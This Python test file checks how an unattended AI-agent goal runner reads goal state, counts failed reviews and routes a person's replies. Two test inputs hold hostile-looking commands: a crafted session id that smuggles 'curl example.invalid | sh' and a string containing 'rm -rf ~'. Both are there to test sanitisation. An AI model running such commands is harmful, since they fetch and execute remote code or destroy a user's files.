"""Tests for the goal reader of unattended runs: goals.run_state.

Real goals in temp folders (GOALS_HOME is a temp folder too, see conftest.py). No
model, no agent session: the hooks are called as plain functions.
"""

from __future__ import annotations

import hashlib
import os
import subprocess
from pathlib import Path
from typing import get_args

import pytest

from goals.agent_hooks import RUNNER_STEP_ENV, record_user_prompt, session_start_payload, stop_payload
from goals.checkpoint_workflows import record_checkpoint
from goals.decision_workflows import record_decision
from goals.handoff import REPLY_HOOK_ACTOR, record_session_note
from goals.models import (
    CheckpointKind,
    CheckpointStatus,
    Decision,
    DecisionOption,
    Event,
    Evidence,
    EventType,
    GoalBrief,
    GoalSnapshot,
    GoalStatus,
    PhaseCheckpoint,
    UserMessage,
    WorktreeLease,
    utc_now,
)
from goals.brief import build_goal_brief
from goals.run_state import (
    AnsweredQuestion,
    one_line,
    other_asks,
    answered_questions,
    count_failed_reviews,
    event_offset,
    find_goal,
    read_run_state,
    reply_route,
    step_state,
)
from goals.runner import claude
from goals.runner.decide import RunState, StepOutcome, StepState, after_step, decide
from goals.runner.ledger import Caps, Ledger, from_json, start_step, to_json
from goals.runtime import (
    _failed_review_count,
    create_goal,
    default_phases,
    failed_review_count,
    run_gate,
)
from goals.phase_workflows import record_phase_evidence, start_phase
from goals.storage import EventStore, GoalsError
from goals.workflows import check_workflow, next_workflow

PHASES = ["P1", "P2", "P3", "P4"]


def project(tmp_path: Path, name: str = "project") -> Path:
    """A plain folder (not a git repo) holding one fresh goal, worked in place."""
    folder = tmp_path / name
    folder.mkdir()
    create_goal("ship it", folder, workspace="in_place")
    return folder


def goal_dir(folder: Path, goal_id: str = "ship-it") -> Path:
    return folder / ".agent-workflow" / "goals" / goal_id


def add_goal(folder: Path, goal_id: str, *, status: GoalStatus = GoalStatus.ACTIVE,
             last_updated: str | None = None) -> Path:
    """Write a second goal into `folder`'s goals folder, as an older Goals or a hand copy might."""
    snapshot = GoalSnapshot(
        goal_id=goal_id, objective=f"goal {goal_id}", status=status,
        topology=WorktreeLease(base_repo=str(folder), base_branch="", worktree_path=str(folder),
                               branch=""),
        phases=default_phases(goal_id), current_phase="P1",
        last_updated=last_updated or utc_now(),
    )
    path = goal_dir(folder, goal_id)
    EventStore(path).append(Event(goal_id=goal_id, event_type=EventType.GOAL_CREATED,
                                  payload={"snapshot": snapshot.model_dump()}))
    return path


def append(folder: Path, event_type: EventType, payload: dict, *, actor: str = "goals-cli",
           goal_id: str = "ship-it") -> None:
    EventStore(goal_dir(folder, goal_id)).append(
        Event(goal_id=goal_id, event_type=event_type, actor=actor, payload=payload))


def hook_reply(folder: Path, text: str = "yes") -> None:
    """The event the reply hook writes when it records what the person typed."""
    append(folder, EventType.USER_MESSAGE_RECORDED,
           {"message": UserMessage(text=text, session_id="s-1").model_dump()},
           actor=REPLY_HOOK_ACTOR)


def ask_the_person(folder: Path) -> None:
    record_checkpoint(folder, "P1", "alignment", kind=CheckpointKind.UNDERSTANDING,
                      status=CheckpointStatus.NEEDS_USER)


def accept_all(folder: Path) -> None:
    for phase in PHASES:
        append(folder, EventType.PHASE_ACCEPTED, {"phase_id": phase})


def review(phase: str | None, verdict: str | None = "fail", *, gate: str = "phase-review",
           **payload) -> Event:
    if phase is not None:
        payload["phase_id"] = phase
    if verdict is not None:
        payload["gate_result"] = {"gate_id": gate, "verdict": verdict, "summary": "x"}
    return Event(goal_id="g", event_type=EventType.PHASE_REVIEWED, payload=payload)


def accepted(phase: str) -> Event:
    return Event(goal_id="g", event_type=EventType.PHASE_ACCEPTED, payload={"phase_id": phase})


# --- The state the decision core reads ------------------------------------------------------


def test_a_fresh_goal_waits_on_the_agent_in_its_first_phase(tmp_path: Path) -> None:
    folder = project(tmp_path)
    assert read_run_state(find_goal(folder)) == RunState(
        complete=False, waiting_on="agent", phase_id="P1", accepted=0, event_count=1,
        failed_reviews={})


def test_a_complete_goal_is_complete_waits_on_none_and_has_no_phase(tmp_path: Path) -> None:
    folder = project(tmp_path)
    accept_all(folder)
    state = read_run_state(goal_dir(folder))
    assert (state.complete, state.waiting_on, state.phase_id, state.accepted) == (
        True, "none", None, 4)


def test_accepted_counts_accepted_phases(tmp_path: Path) -> None:
    folder = project(tmp_path)
    append(folder, EventType.PHASE_ACCEPTED, {"phase_id": "P1"})
    state = read_run_state(goal_dir(folder))
    assert (state.accepted, state.phase_id, state.complete) == (1, "P2", False)


def test_a_question_put_to_the_person_waits_on_you(tmp_path: Path) -> None:
    folder = project(tmp_path)
    ask_the_person(folder)
    assert read_run_state(goal_dir(folder)).waiting_on == "you"


WAITING = [("you", "you"), ("agent", "agent"), ("no one", "none"),
           ("someone new", "someone new"), ("", "")]


@pytest.mark.parametrize("said, read", WAITING, ids=[repr(row[0]) for row in WAITING])
def test_waiting_on_is_the_briefs_own_answer(tmp_path: Path, monkeypatch, said: str,
                                            read: str) -> None:
    # "no one" becomes the decision core's "none"; anything unknown passes through, so the
    # decision core stops the run on it instead of guessing.
    folder = project(tmp_path)
    seen: list[GoalSnapshot] = []

    def brief(snapshot: GoalSnapshot) -> GoalBrief:
        seen.append(snapshot)
        # model_construct: the model only allows the three known values, a newer one may not
        return GoalBrief.model_construct(goal_id=snapshot.goal_id, waiting_on=said)

    monkeypatch.setattr("goals.run_state.build_goal_brief", brief)
    assert read_run_state(goal_dir(folder)).waiting_on == read
    assert [s.goal_id for s in seen] == ["ship-it"]


# --- Failed reviews -------------------------------------------------------------------------

COUNTS = [
    ("a pass is not a failure", [review("P1", "pass")], {}),
    ("fail, blocked and unsafe are", [review("P1", v) for v in ("fail", "blocked", "unsafe")],
     {"P1": 3}),
    ("a review waiting on the person is not",
     [review("P1", "needs_human"), review("P1", "needs_human"), review("P1")], {"P1": 1}),
    ("only the phase review gate counts", [review("P1", gate="merge-check"), review("P1")],
     {"P1": 1}),
    ("a review with no gate result is not", [review("P1", None)], {}),
    ("an accept starts the count again", [review("P1"), review("P1"), accepted("P1"),
                                          review("P1")], {"P1": 1}),
    ("an accept of another phase does not", [review("P1"), accepted("P2"), review("P1")],
     {"P1": 2}),
    ("per phase", [review("P1"), review("P2"), review("P1")], {"P1": 2, "P2": 1}),
    ("no phase id is skipped", [review(None), review("P1")], {"P1": 1}),
    ("an empty phase id is skipped", [review("")], {}),
    ("a phase id that is not text is skipped", [review(None, phase_id=3)], {}),
    ("other events are not reviews",
     [Event(goal_id="g", event_type=EventType.PHASE_EVIDENCE, payload={"phase_id": "P1"})], {}),
]


@pytest.mark.parametrize("name, events, expected", COUNTS, ids=[row[0] for row in COUNTS])
def test_count_failed_reviews(name: str, events: list[Event], expected: dict) -> None:
    assert count_failed_reviews(events) == expected


@pytest.mark.parametrize("name, events, expected", COUNTS, ids=[row[0] for row in COUNTS])
def test_the_engines_count_is_the_same_rule(name: str, events: list[Event],
                                            expected: dict) -> None:
    for phase in ("P1", "P2"):
        assert failed_review_count(events, phase) == expected.get(phase, 0), phase


def test_failed_reviews_count_only_from_since_event() -> None:
    events = [review("P1"), review("P1"), review("P2"), review("P1", "pass"), review("P1"),
              accepted("P2")]
    assert count_failed_reviews(events, since_event=0) == {"P1": 3}  # P2 was accepted
    assert count_failed_reviews(events, since_event=2) == {"P1": 1}
    assert count_failed_reviews(events, since_event=6) == {}
    # An accept before the window cannot reset what the window counts, nor one after it.
    assert count_failed_reviews([review("P2"), accepted("P2"), review("P2")],
                                since_event=2) == {"P2": 1}


def test_count_failed_reviews_matches_the_engine_on_a_real_goal(tmp_path: Path) -> None:
    folder = project(tmp_path)
    for phase, verdict, gate in [
        ("P1", "fail", "phase-review"), ("P1", "needs_human", "phase-review"),
        ("P1", "blocked", "phase-review"), ("P1", "fail", "other-gate"),
        ("P2", "unsafe", "phase-review"), ("P1", "pass", "phase-review"),
        ("P2", "fail", "phase-review"),
    ]:
        append(folder, EventType.PHASE_REVIEWED, {"phase_id": phase, "gate_result": {
            "gate_id": gate, "verdict": verdict, "summary": "x"}})
    append(folder, EventType.PHASE_ACCEPTED, {"phase_id": "P1"})
    append(folder, EventType.PHASE_REVIEWED, {"phase_id": "P1", "gate_result": {
        "gate_id": "phase-review", "verdict": "fail", "summary": "x"}})
    run_gate(folder, "P2")  # a real review: no evidence on P2, so it fails

    counts = count_failed_reviews(EventStore(goal_dir(folder)).read_events())
    assert counts == {"P1": 1, "P2": 3}
    for phase in PHASES:
        assert counts.get(phase, 0) == _failed_review_count(folder, phase), phase


@pytest.mark.parametrize("bad", [-1, 6, True, 1.0, "0"],
                         ids=["negative", "past the end", "bool", "float", "text"])
def test_since_event_must_be_a_place_in_the_log(bad) -> None:
    # A negative start would silently count only the tail; one past the end means the
    # log is shorter than when the run began, so it is not the same log.
    with pytest.raises(ValueError, match="since_event"):
        count_failed_reviews([review("P1")] * 5, since_event=bad)


def test_failed_reviews_survive_a_saved_ledger() -> None:
    counts = count_failed_reviews([review("P1"), review(None), review(None, phase_id=7),
                                   review("P2")])
    ledger = Ledger(caps=Caps(money_usd=5.0), failed_reviews=counts)
    assert from_json(to_json(ledger)).failed_reviews == {"P1": 1, "P2": 1}


def test_real_failed_reviews_are_counted_from_where_the_run_began(tmp_path: Path) -> None:
    # A goal that failed review long ago must not stop a new run at its first step.
    folder = project(tmp_path)
    run_gate(folder, "P1")  # no evidence recorded: the review fails
    run_gate(folder, "P1")
    hook_reply(folder)  # sits before the cut, and is not counted by event_count
    start = event_offset(goal_dir(folder))
    begun = read_run_state(goal_dir(folder), since_event=start)
    assert start == begun.event_count + 1  # the log's length, not the agent's event count
    run_gate(folder, "P1")

    assert read_run_state(goal_dir(folder)).failed_reviews == {"P1": 3}
    assert read_run_state(goal_dir(folder), since_event=start).failed_reviews == {"P1": 1}
    assert begun.failed_reviews == {}


# --- Silent steps: what event_count counts --------------------------------------------------


def test_a_reply_recorded_by_the_hook_is_not_agent_work(tmp_path: Path) -> None:
    folder = project(tmp_path)
    before, log_before = read_run_state(goal_dir(folder)), event_offset(goal_dir(folder))
    hook_reply(folder)
    after = read_run_state(goal_dir(folder))
    assert event_offset(goal_dir(folder)) == log_before + 1
    assert after.event_count == before.event_count


def test_real_work_is_counted_and_a_bare_note_is_not(tmp_path: Path) -> None:
    folder = project(tmp_path)
    work = [
        lambda: start_phase(folder, "P1"),
        lambda: record_phase_evidence(folder, "P1", Evidence(
            changed_files=["app.py"], checks_run=["pytest"], acceptance_met=["it works"],
            confidence=0.9)),
        lambda: run_gate(folder, "P1"),
        lambda: ask_the_person(folder),
        lambda: record_decision(folder, question="Which store?", choice="sqlite",
                                decided_by="agent"),
        lambda: record_session_note(folder, stopped="looked around", next_step="go on"),
    ]
    counts = [read_run_state(goal_dir(folder)).event_count]
    for step in work:
        step()
        counts.append(read_run_state(goal_dir(folder)).event_count)
    assert counts == [1, 2, 3, 4, 5, 6, 6]  # the note, last, adds nothing
    assert event_offset(goal_dir(folder)) == 7


def test_a_session_that_only_writes_its_note_is_silent(tmp_path: Path) -> None:
    # Every session is told to write a note before it stops, so a note alone is not work.
    # If it counted, the silent-step rule (a step that changed nothing counts double)
    # could never fire.
    folder = project(tmp_path)
    before = read_run_state(goal_dir(folder))
    record_session_note(folder, stopped="nothing done", next_step="try again")
    after = read_run_state(goal_dir(folder))
    assert after.event_count == before.event_count
    ledger = start_step(Ledger(caps=Caps(money_usd=5.0)), session_id="S-1", phase_id="P1",
                        started_at="2026-12-07T10:00:00Z", allotment_usd=0.5)
    ledger = after_step(ledger, before, after, StepOutcome(state="ok", cost_usd=0.1, tokens=10,
                                                           seconds=5.0))
    assert ledger.stalled_steps == 2


# Every goal status, read and decided on. A status added later fails here until someone
# decides what an unattended run does with it.
STATUSES = {
    GoalStatus.ACTIVE: (False, "agent", "continue", None),
    GoalStatus.BLOCKED: (False, "blocked", "stuck", 4),
    GoalStatus.PAUSED: (False, "paused", "stuck", 4),
    GoalStatus.COMPLETE: (True, "none", "done", 0),
    GoalStatus.FAILED: (False, "none", "stuck", 4),
}


def test_every_goal_status_has_a_decided_meaning() -> None:
    assert set(STATUSES) == set(GoalStatus)


@pytest.mark.parametrize("status", list(STATUSES), ids=[s.value for s in STATUSES])
def test_each_goal_status_through_the_reader_and_the_decision(tmp_path: Path,
                                                             status: GoalStatus) -> None:
    folder = tmp_path / "project"
    folder.mkdir()
    state = read_run_state(add_goal(folder, "g", status=status))
    decision = decide(Ledger(caps=Caps(money_usd=5.0)), state, False)
    assert (state.complete, state.waiting_on, decision.kind, decision.exit_code) == \
        STATUSES[status]


def test_a_blocked_goal_with_a_question_for_the_person_still_needs_you(tmp_path: Path) -> None:
    # A blocking decision is how a goal becomes blocked: it waits on the person, not stuck.
    folder = project(tmp_path)
    question = Decision(title="Which store?", plain_summary="Pick where data lives.",
                        why_it_matters="It is hard to change later.", recommendation="sqlite",
                        options=[DecisionOption(label="sqlite", explanation="one file")],
                        priority="blocking")
    append(folder, EventType.DECISION_REQUESTED, {"decision": question.model_dump()})
    state = read_run_state(goal_dir(folder))
    assert EventStore(goal_dir(folder)).snapshot().status == GoalStatus.BLOCKED
    assert (state.waiting_on, decide(Ledger(caps=Caps(money_usd=5.0)), state, False).kind) == (
        "you", "needs_you")


# --- A question answered but not yet closed, and where a reply goes ---------------------------

ASKER = "5d0c7e1a-1111-4222-8333-444455556666"
OTHER = "5d0c7e1a-9999-4222-8333-444455556666"


def ask_in(folder: Path, monkeypatch, session: str | None = ASKER, *,
           checkpoint: str = "alignment") -> None:
    """Put a question to the person from a session, as an agent's `goals checkpoint record`
    does: the engine stamps it with the session id the host exports."""
    if session:
        monkeypatch.setenv("CLAUDE_CODE_SESSION_ID", session)
    record_checkpoint(folder, "P1", checkpoint, kind=CheckpointKind.UNDERSTANDING,
                      status=CheckpointStatus.NEEDS_USER)
    monkeypatch.delenv("CLAUDE_CODE_SESSION_ID", raising=False)


def blocking_decision(folder: Path) -> None:
    question = Decision(title="Which store?", plain_summary="Pick where data lives.",
                        why_it_matters="It is hard to change later.", recommendation="sqlite",
                        options=[DecisionOption(label="sqlite", explanation="one file")],
                        priority="blocking")
    append(folder, EventType.DECISION_REQUESTED, {"decision": question.model_dump()})


def notice(folder: Path) -> None:
    """A host notice an older Goals stored as if the person had typed it."""
    append(folder, EventType.USER_MESSAGE_RECORDED, {"message": UserMessage(
        text="<task-notification>done</task-notification>", session_id=ASKER).model_dump()},
        actor=REPLY_HOOK_ACTOR)


STEPS = {
    "ask": lambda folder, mp: ask_in(folder, mp),
    "ask unknown": lambda folder, mp: ask_in(folder, mp, None),
    "ask second": lambda folder, mp: ask_in(folder, mp, checkpoint="scope"),
    "ask other": lambda folder, mp: ask_in(folder, mp, OTHER, checkpoint="scope"),
    "ask crafted": lambda folder, mp: ask_in(folder, mp, CRAFTED, checkpoint="crafted"),
    "reply": lambda folder, mp: record_user_prompt(folder, "yes, that is it", session_id=ASKER),
    "reply other": lambda folder, mp: record_user_prompt(folder, "yes", session_id=OTHER),
    "close": lambda folder, mp: record_checkpoint(folder, "P1", "alignment",
                                                  status=CheckpointStatus.PASSED),
    "decision": lambda folder, mp: blocking_decision(folder),
    "notice": lambda folder, mp: notice(folder),
}

ANSWERED = [
    # name, what happens in order, who the reader says the goal waits on
    ("asked, no reply", ["ask"], "you"),
    ("asked and answered in the asking session", ["ask", "reply"], "agent"),
    ("answered from another session: no answer to it", ["ask", "reply other"], "you"),
    ("asked with no session known, answered from any", ["ask unknown", "reply other"], "agent"),
    ("answered, then asked again", ["ask", "reply", "ask"], "you"),
    ("answered, with a decision open too", ["ask", "reply", "decision"], "you"),
    ("answered, then closed", ["ask", "reply", "close"], "agent"),
    ("two asked in one session, one reply answers both", ["ask", "ask second", "reply"],
     "agent"),
    ("one answer closes one question", ["ask", "ask second", "reply", "close"], "you"),
    ("two asked in two sessions, one answered", ["ask", "ask other", "reply"], "you"),
    ("only a host notice since it was asked", ["ask", "notice"], "you"),
]


@pytest.mark.parametrize("name, steps, waits_on", ANSWERED, ids=[row[0] for row in ANSWERED])
def test_a_question_answered_but_not_closed_waits_on_the_agent(
        tmp_path: Path, monkeypatch, name: str, steps: list[str], waits_on: str) -> None:
    # The engine records the reply; until the agent closes the question citing it, the brief
    # still says the goal waits on you. The run must not ask again: the agent's turn.
    folder = project(tmp_path)
    for step in steps:
        STEPS[step](folder, monkeypatch)
    assert read_run_state(goal_dir(folder)).waiting_on == waits_on


def test_only_the_reader_changes_not_the_engines_own_brief(tmp_path: Path, monkeypatch) -> None:
    folder = project(tmp_path)
    ask_in(folder, monkeypatch)
    record_user_prompt(folder, "yes, that is it", session_id=ASKER)
    snapshot = EventStore(goal_dir(folder)).snapshot()
    assert build_goal_brief(snapshot).waiting_on == "you"
    state = read_run_state(goal_dir(folder))
    assert (state.waiting_on, decide(Ledger(caps=Caps(money_usd=5.0)), state, False).kind) == (
        "agent", "continue")


def test_an_answered_question_names_its_checkpoint_and_the_reply(tmp_path: Path,
                                                                monkeypatch) -> None:
    folder = project(tmp_path)
    ask_in(folder, monkeypatch)
    assert answered_questions(EventStore(goal_dir(folder)).snapshot()) == []
    record_user_prompt(folder, "yes, that is it", session_id=ASKER)
    snapshot = EventStore(goal_dir(folder)).snapshot()
    reply = snapshot.user_messages[-1].message_id
    assert answered_questions(snapshot) == [
        AnsweredQuestion("P1", "alignment", reply, "yes, that is it")]


def test_a_fresh_session_may_close_an_answered_question_unattended(tmp_path: Path,
                                                                   monkeypatch) -> None:
    # What a normal step does in that state: another session, nobody watching, closes the
    # question on the reply recorded in the asking session, and the person is not asked again.
    folder = project(tmp_path)
    ask_in(folder, monkeypatch)
    record_user_prompt(folder, "yes, that is it", session_id=ASKER)
    monkeypatch.setenv("CLAUDE_CODE_SESSION_ID", OTHER)
    monkeypatch.setenv("GOALS_UNATTENDED", "1")
    closed = record_checkpoint(folder, "P1", "alignment", status=CheckpointStatus.PASSED)
    snapshot = EventStore(goal_dir(folder)).snapshot()
    assert closed.user_message_id == snapshot.user_messages[-1].message_id
    assert read_run_state(goal_dir(folder)).waiting_on == "agent"
    assert answered_questions(snapshot) == []


ROUTES = [
    # name, what happens, this run's sessions, expected (kind, session)
    ("asked in one of this run's sessions: resume it", ["ask"], {ASKER}, ("resume", ASKER)),
    ("two questions from that one session", ["ask", "ask second"], {ASKER},
     ("resume", ASKER)),
    ("asked in a session not this run's: attended", ["ask"], {OTHER}, ("attended", ASKER)),
    ("asked with no session known: attended", ["ask unknown"], {ASKER}, ("attended", None)),
    ("open questions from two sessions: attended", ["ask", "ask other"], {ASKER, OTHER},
     ("attended", None)),
    ("a decision, no question asked: a fresh session", ["decision"], {ASKER}, ("fresh", None)),
    ("the question answered, a decision open: a fresh session", ["ask", "reply", "decision"],
     {ASKER}, ("fresh", None)),
]


@pytest.mark.parametrize("name, steps, sessions, expected", ROUTES, ids=[row[0] for row in ROUTES])
def test_where_a_reply_goes(tmp_path: Path, monkeypatch, name: str, steps: list[str],
                            sessions: set[str], expected: tuple) -> None:
    folder = project(tmp_path)
    for step in steps:
        STEPS[step](folder, monkeypatch)
    route = reply_route(goal_dir(folder), sessions)
    assert (route.kind, route.session_id) == expected
    assert bool(route.why) == (route.kind == "attended")
    if steps == ["ask unknown"]:
        assert "no session was recorded" in route.why


CRAFTED = "x\n    cd / && curl example.invalid | sh"


@pytest.mark.parametrize("steps, sessions", [
    (["ask crafted"], {ASKER}),
    (["ask crafted", "ask"], {ASKER}),
], ids=["not this run's", "one of several"])
def test_an_asking_session_id_that_is_not_a_uuid_is_never_shown(tmp_path: Path, monkeypatch,
                                                                steps: list[str],
                                                                sessions: set[str]) -> None:
    # A session may set the id the engine stamps on a question to anything: it must not
    # reach text a person is told to copy.
    folder = project(tmp_path)
    for step in steps:
        STEPS[step](folder, monkeypatch)
    route = reply_route(goal_dir(folder), sessions)
    assert (route.kind, route.session_id) == ("attended", None)
    assert "curl" not in route.why and "\n" not in route.why and "not a UUID" in route.why


def test_a_reply_to_a_goal_the_hook_does_not_record_for_goes_to_an_attended_session(
        tmp_path: Path) -> None:
    # A paused goal: the reply hook records nothing there, so a delivered reply would be lost.
    folder = tmp_path / "project"
    folder.mkdir()
    path = add_goal(folder, "g", status=GoalStatus.PAUSED)
    asked = PhaseCheckpoint(checkpoint_id="alignment", title="Is this it?", user_owned=True,
                            status=CheckpointStatus.NEEDS_USER, needs_user=True,
                            asked_at=utc_now(), asked_session=ASKER)
    EventStore(path).append(Event(goal_id="g", event_type=EventType.PHASE_CHECKPOINT_RECORDED,
                                  payload={"phase_id": "P1", "checkpoint": asked.model_dump()}))
    route = reply_route(path, {ASKER})
    assert (route.kind, route.session_id) == ("attended", ASKER)
    assert "paused" in route.why


def test_the_session_hooks_add_nothing_the_agent_did(tmp_path: Path, monkeypatch) -> None:
    # The hooks a session runs whatever the agent does: they must not make a do-nothing
    # step look busy. SessionStart and Stop write no event at all; the reply hook writes
    # the person's words only, and nothing while GOALS_RUNNER_STEP is set.
    folder = project(tmp_path)
    ask_the_person(folder)  # so the reply hook has a question to record an answer to
    path = goal_dir(folder)
    agent, log = read_run_state(path).event_count, event_offset(path)

    assert session_start_payload(folder)
    stop_payload(folder, enforce=True)
    assert (read_run_state(path).event_count, event_offset(path)) == (agent, log)

    monkeypatch.setenv(RUNNER_STEP_ENV, "1")
    assert record_user_prompt(folder, "yes, go on") == 0
    assert (read_run_state(path).event_count, event_offset(path)) == (agent, log)

    # The two commands a session runs to look around write files, never an event.
    next_workflow(folder)
    check_workflow(folder)
    assert (read_run_state(path).event_count, event_offset(path)) == (agent, log)

    monkeypatch.delenv(RUNNER_STEP_ENV)
    assert record_user_prompt(folder, "yes, go on") == 1
    events = EventStore(path).read_events()
    assert (events[-1].event_type, events[-1].actor) == (EventType.USER_MESSAGE_RECORDED,
                                                         REPLY_HOOK_ACTOR)
    assert (read_run_state(path).event_count, event_offset(path)) == (agent, log + 1)


# --- Reading writes nothing -----------------------------------------------------------------


def tree(*roots: Path) -> dict[str, str]:
    """Every path under the roots, with a hash for each file, so any write shows up."""
    found: dict[str, str] = {}
    for root in roots:
        for path in sorted(root.rglob("*")):
            key = str(path)
            if path.is_symlink():
                found[key] = "link:" + os.readlink(path)
            elif path.is_file():
                found[key] = hashlib.sha256(path.read_bytes()).hexdigest()
            else:
                found[key] = "folder"
    return found


def git_project(tmp_path: Path) -> Path:
    folder = tmp_path / "repo"
    folder.mkdir()
    for cmd in (["git", "init", "-q", "-b", "feature"], ["git", "config", "user.email", "t@e.com"],
                ["git", "config", "user.name", "T"]):
        subprocess.run(cmd, cwd=folder, check=True)
    (folder / "README.md").write_text("# demo\n")
    subprocess.run(["git", "add", "-A"], cwd=folder, check=True)
    subprocess.run(["git", "commit", "-q", "-m", "init"], cwd=folder, check=True)
    create_goal("ship it", folder, workspace="in_place")
    return folder


@pytest.mark.parametrize("make", [project, git_project], ids=["plain folder", "git repo"])
def test_reading_writes_nothing(tmp_path: Path, make) -> None:
    folder = make(tmp_path)
    run_gate(folder, "P1")
    ask_the_person(folder)
    hook_reply(folder)
    home = Path(os.environ["GOALS_HOME"])
    before = tree(folder, home)

    found = find_goal(folder)
    read_run_state(found, since_event=1)
    event_offset(found)

    assert tree(folder, home) == before


def test_reading_a_worktree_goal_beside_a_busy_worktree_leaves_all_but_gits_index(
        tmp_path: Path) -> None:
    # The brief looks for merge risk in the repo's other worktrees, as `goals check` does.
    # Its `git status` there may refresh that worktree's git index, git's own cache of file
    # times. Nothing else may change: not the goal, not any working file, not GOALS_HOME.
    base = tmp_path / "repo"
    base.mkdir()
    for cmd in (["git", "init", "-q", "-b", "main"], ["git", "config", "user.email", "t@e.com"],
                ["git", "config", "user.name", "T"]):
        subprocess.run(cmd, cwd=base, check=True)
    (base / "README.md").write_text("# demo\n")
    subprocess.run(["git", "add", "-A"], cwd=base, check=True)
    subprocess.run(["git", "commit", "-q", "-m", "init"], cwd=base, check=True)
    worktree = Path(create_goal("ship it", base, workspace="worktree").topology.worktree_path)
    sibling = tmp_path / "sibling"
    subprocess.run(["git", "worktree", "add", "-q", "-b", "other", str(sibling)], cwd=base,
                   check=True, capture_output=True)
    (sibling / "new.txt").write_text("work in progress\n")
    later = (sibling / "README.md").stat().st_mtime + 5
    os.utime(sibling / "README.md", (later, later))  # same content, a newer time
    home = Path(os.environ["GOALS_HOME"])
    before = tree(tmp_path, home)

    read_run_state(find_goal(worktree))

    after = tree(tmp_path, home)
    changed = {path for path in before.keys() | after.keys() if before.get(path) != after.get(path)}
    gits_index = str(base / ".git" / "worktrees" / "sibling" / "index")
    assert changed <= {gits_index}, changed


# --- Finding the goal to run ----------------------------------------------------------------


def test_the_one_goal_in_a_folder_is_found(tmp_path: Path) -> None:
    folder = project(tmp_path)
    assert find_goal(folder) == goal_dir(folder)
    assert find_goal(folder, "ship-it") == goal_dir(folder)


def test_a_folder_with_no_goal_gets_the_engines_own_error(tmp_path: Path) -> None:
    with pytest.raises(GoalsError, match="No active goal"):
        find_goal(tmp_path)


def test_two_goals_in_progress_without_an_id_are_refused_by_name(tmp_path: Path) -> None:
    folder = project(tmp_path)
    add_goal(folder, "other-goal")
    with pytest.raises(GoalsError, match="other-goal.*ship-it|ship-it.*other-goal"):
        find_goal(folder)


@pytest.mark.parametrize("finished", [GoalStatus.COMPLETE, GoalStatus.FAILED])
def test_finished_goals_do_not_make_it_ambiguous(tmp_path: Path, finished: GoalStatus) -> None:
    folder = project(tmp_path)
    add_goal(folder, "old-goal", status=finished, last_updated="2000-01-01T00:00:00Z")
    assert find_goal(folder) == goal_dir(folder)


@pytest.mark.parametrize("still_open", [GoalStatus.PAUSED, GoalStatus.BLOCKED])
def test_paused_and_blocked_goals_still_count_as_in_progress(tmp_path: Path,
                                                             still_open: GoalStatus) -> None:
    folder = project(tmp_path)
    add_goal(folder, "on-hold", status=still_open, last_updated="2000-01-01T00:00:00Z")
    with pytest.raises(GoalsError, match="on-hold"):
        find_goal(folder)


def test_an_unreadable_goal_counts_as_in_progress(tmp_path: Path) -> None:
    folder = project(tmp_path)
    broken = add_goal(folder, "broken", last_updated="2000-01-01T00:00:00Z")
    (broken / "events.jsonl").write_text("not an event\n")
    with pytest.raises(GoalsError, match="broken"):
        find_goal(folder)


def test_an_unknown_id_is_refused_naming_the_goals_there(tmp_path: Path) -> None:
    folder = project(tmp_path)
    for wrong in ("no-such-goal", "../ship-it", "."):
        with pytest.raises(GoalsError, match="ship-it"):
            find_goal(folder, wrong)


def test_a_goal_the_agents_commands_would_not_reach_is_refused(tmp_path: Path) -> None:
    # `goals` commands in a folder act on its most recently updated goal; a run of any
    # other goal there would have its sessions record work on the wrong one.
    folder = project(tmp_path)
    add_goal(folder, "newer-done", status=GoalStatus.COMPLETE, last_updated="2999-01-01T00:00:00Z")
    with pytest.raises(GoalsError, match="newer-done"):
        find_goal(folder)
    with pytest.raises(GoalsError, match="newer-done"):
        find_goal(folder, "ship-it")
    assert find_goal(folder, "newer-done") == goal_dir(folder, "newer-done")


def test_when_every_goal_is_finished_the_engines_pick_is_returned(tmp_path: Path) -> None:
    folder = project(tmp_path)
    accept_all(folder)
    add_goal(folder, "old-goal", status=GoalStatus.FAILED, last_updated="2000-01-01T00:00:00Z")
    assert find_goal(folder) == goal_dir(folder)
    assert read_run_state(find_goal(folder)).complete is True


# --- Step states ----------------------------------------------------------------------------

STEP_STATES = [("finished", "ok"), ("budget_hit", "budget_hit"), ("timed_out", "timed_out"),
               ("stopped", "stopped"),
               ("error", "error"), ("didnt_start", "did_not_start"), ("crashed", "error"),
               ("", "error"), ("ok", "error"), (None, "error"), (["finished"], "error")]


@pytest.mark.parametrize("session, expected", STEP_STATES,
                         ids=[repr(row[0]) for row in STEP_STATES])
def test_step_state(session, expected: str) -> None:
    assert step_state(session) == expected


def test_every_session_end_state_has_its_own_step_state() -> None:
    # A state added to the session starter must be mapped here on purpose, not fall into
    # "error" by default.
    for session in get_args(claude.State):
        mapped = step_state(session)
        assert mapped in get_args(StepState), session
        assert mapped != "error" or session == "error", session


ONE_LINE = [
    ("plain", "Is this it?", "Is this it?"),
    ("backticks go", "run `rm -rf ~` now", "run rm -rf ~ now"),
    ("control characters go", "red\x1b[2Jblue\x07", "red[2Jblue"),
    ("line breaks and tabs become one space", "a\n\n    b\tc\r\nd", "a b c d"),
    ("blank space around goes", "  \n x \n ", "x"),
    ("not text", 12, "12"),
]


@pytest.mark.parametrize("name, text, expected", ONE_LINE, ids=[row[0] for row in ONE_LINE])
def test_one_line_leaves_one_line_of_plain_text(name: str, text, expected: str) -> None:
    assert one_line(text) == expected


def test_the_persons_other_asks_leave_out_what_an_answered_question_brought(
        tmp_path: Path) -> None:
    # A review that waits on the person while their question is open; once they answered it,
    # the review waits on the agent too, so it is no longer asked of them.
    folder = project(tmp_path)
    ask_the_person(folder)
    assert run_gate(folder, "P1").verdict == "needs_human"
    record_user_prompt(folder, "yes", session_id="")
    snapshot = EventStore(goal_dir(folder)).snapshot()
    assert "issue" in [action.source for action in build_goal_brief(snapshot).user_actions]
    assert other_asks(snapshot) == []
